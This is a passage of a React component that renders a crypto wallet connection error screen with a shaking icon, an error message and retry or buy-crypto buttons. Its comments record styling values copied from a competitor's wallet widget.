        <span style={{ color: '#fff', fontSize: 16, fontWeight: 600, letterSpacing: '-0.64px' }}>
          {walletName}
        </span>
      </div>

      {/* Separator */}
      <div style={{ height: 1, backgroundColor: 'rgba(255,255,255,0.1)' }} />

      {/* Content — competitor: padding m/xl/2xl/xl = 14px 20px 32px 20px, gap xl = 20px */}
      <div style={{
        flex: 1, display: 'flex', flexDirection: 'column',
        alignItems: 'center', justifyContent: 'center',
        padding: '14px 20px 32px 20px', gap: 20,
      }}>
        {/* Wallet icon + error badge — competitor: wui-flex > wui-wallet-image + wui-icon-box
            [data-error='true'] > wui-flex:first-child { animation: shake 250ms cubic-bezier(0.36, 0.07, 0.19, 0.97) both } */}
        <div style={{
          position: 'relative', display: 'flex', alignItems: 'center', justifyContent: 'center',
          animation: 'appkit-shake 250ms cubic-bezier(0.36, 0.07, 0.19, 0.97) both',
        }}>
          {/* wui-wallet-image size="lg" = 80x80, borderRadius clamp(0, borderRadius-m, 24px) = 24px */}
          <div style={{
            width: 80, height: 80, borderRadius: 24, overflow: 'hidden',
            backgroundColor: 'rgba(255,255,255,0.02)',
            display: 'flex', alignItems: 'center', justifyContent: 'center',
            position: 'relative',
          }}>
            <img src={walletIcon} alt={walletName} style={{ width: '100%', height: '100%', objectFit: 'cover' }} />
            <div style={{
              position: 'absolute', inset: 0, borderRadius: 'inherit',
              border: '1px solid rgba(255,255,255,0.1)', pointerEvents: 'none',
            }} />
          </div>
          {/* wui-icon-box size="sm"(24px) backgroundColor="error-100" background="opaque" icon="close"
              border borderColor="wui-color-bg-125"
              Position: right/bottom = calc(--wui-spacing-3xs * -1) = -4px
              Dark theme: bg=#3c2426, icon color=#f25a67, border=2px solid bg-125(#1e1f1f) */}
          <div style={{
            position: 'absolute',
            right: -4, bottom: -4,
            width: 24, height: 24, borderRadius: '50%',
            backgroundColor: '#3c2426',
            border: '2px solid #141414',
            display: 'flex', alignItems: 'center', justifyContent: 'center',
            zIndex: 1,
          }}>
            <svg width="10" height="10" viewBox="0 0 16 16" fill="none">
              <path d="M3.5 3.5L12.5 12.5M3.5 12.5L12.5 3.5" stroke="#f25a67" strokeWidth="1.5" strokeLinecap="round" />
            </svg>
          </div>
        </div>

        {/* Text — competitor: gap xs = 8px, header color error-110=#f05142, text color fg-200=#949e9e */}
        <div style={{ display: 'flex', flexDirection: 'column', alignItems: 'center', gap: 8 }}>
          <span style={{
            color: '#f05142',
            fontSize: 16, fontWeight: 500,
            letterSpacing: '-0.64px', lineHeight: '1.2',
            textAlign: 'center',
          }}>{errorInfo.header}</span>
          <span style={{
            color: '#949e9e', fontSize: 14, fontWeight: 500,
            letterSpacing: '-0.56px', lineHeight: '1.2',
            textAlign: 'center', width: '100%', padding: '0 16px',
          }}>{errorInfo.text}</span>
        </div>

        {/* Buttons — competitor: gap 1xs = 10px, margin-top xxs = 6px
            "Try again": icon=refresh, variant=inverse (bg:#fff, color:#000), border-radius 28px
            "Buy crypto": icon=card, variant=main (bg:accent-100=#667dff, color:#fff), border-radius 28px
            Both size=md: padding 9px 16px, gap xs=8px between icon and text */}
        <div style={{ display: 'flex', gap: 10, marginTop: 6 }}>
          {/* Try again — variant=inverse: white bg, black text */}
          <button
            onClick={handleTryAgain}
            style={{
              display: 'flex', alignItems: 'center', justifyContent: 'center',
              gap: 8, padding: '9px 16px', borderRadius: 28,
              border: 'none', cursor: 'pointer',
              backgroundColor: '#fff', color: '#000',
              fontSize: 16, fontWeight: 600, fontFamily: 'inherit',
              boxShadow: 'inset 0 0 0 1px rgba(255,255,255,0.1)',
              transition: 'opacity 200ms ease',
            }}
            onMouseEnter={e => e.currentTarget.style.opacity = '0.85'}
            onMouseLeave={e => e.currentTarget.style.opacity = '1'}
          >
            <svg width="16" height="16" viewBox="0 0 16 16" fill="none">
              <path d="M14 8A6 6 0 1 1 3.05 5.74" stroke="currentColor" strokeWidth="1.5" strokeLinecap="round" />
              <path d="M7 3.5L3 5.74 1.5 1.5" stroke="currentColor" strokeWidth="1.5" strokeLinecap="round" strokeLinejoin="round" />
            </svg>
            Try again
          </button>

          {/* Buy crypto — variant=main: accent bg, white text */}
          {showBuyCrypto && (
            <button
              onClick={handleBuyCrypto}
              style={{
                display: 'flex', alignItems: 'center', justifyContent: 'center',
                gap: 8, padding: '9px 16px', borderRadius: 28,
                border: 'none', cursor: 'pointer',
                backgroundColor: '#667dff', color: '#fff',
                fontSize: 16, fontWeight: 600, fontFamily: 'inherit',
                boxShadow: 'inset 0 0 0 1px rgba(255,255,255,0.1)',
                transition: 'opacity 200ms ease',
              }}
              onMouseEnter={e => e.currentTarget.style.opacity = '0.85'}
              onMouseLeave={e => e.currentTarget.style.opacity = '1'}
            >
              <svg width="16" height="16" viewBox="0 0 16 16" fill="none">
                <rect x="1" y="4" width="14" height="10" rx="2" stroke="currentColor" strokeWidth="1.5" />
                <path d="M1 8h14M4 4V2.5a1.5 1.5 0 0 1 3 0V4M9 4V2.5a1.5 1.5 0 0 1 3 0V4" stroke="currentColor" strokeWidth="1.5" strokeLinecap="round" />
              </svg>
              Buy crypto
            </button>
          )}

          {/* Connect another account — variant=main for badWallet */}
          {showConnectAnother && (
            <button
              onClick={handleTryAgain}
              style={{
                display: 'flex', alignItems: 'center', justifyContent: 'center',
                gap: 8, padding: '9px 16px', borderRadius: 28,
                border: 'none', cursor: 'pointer',
                backgroundColor: '#667dff', color: '#fff',
                fontSize: 16, fontWeight: 600, fontFamily: 'inherit',
                boxShadow: 'inset 0 0 0 1px rgba(255,255,255,0.1)',
                transition: 'opacity 200ms ease',
              }}
              onMouseEnter={e => e.currentTarget.style.opacity = '0.85'}
              onMouseLeave={e => e.currentTarget.style.opacity = '1'}
            >
              Connect another account
            </button>
          )}
        </div>
      </div>

      {/* Competitor CSS from offset 479450: @keyframes shake { 0%{translateX(0)} 25%{translateX(3px)} 50%{translateX(-3px)} 75%{translateX(3px)} 100%{translateX(0)} } */}
      <style>{`
        @keyframes appkit-shake {
          0% { transform: translateX(0); }
          25% { transform: translateX(3px); }
          50% { transform: translateX(-3px); }
          75% { transform: translateX(3px); }
          100% { transform: translateX(0); }
        }
      `}</style>
    </div>
  );
}
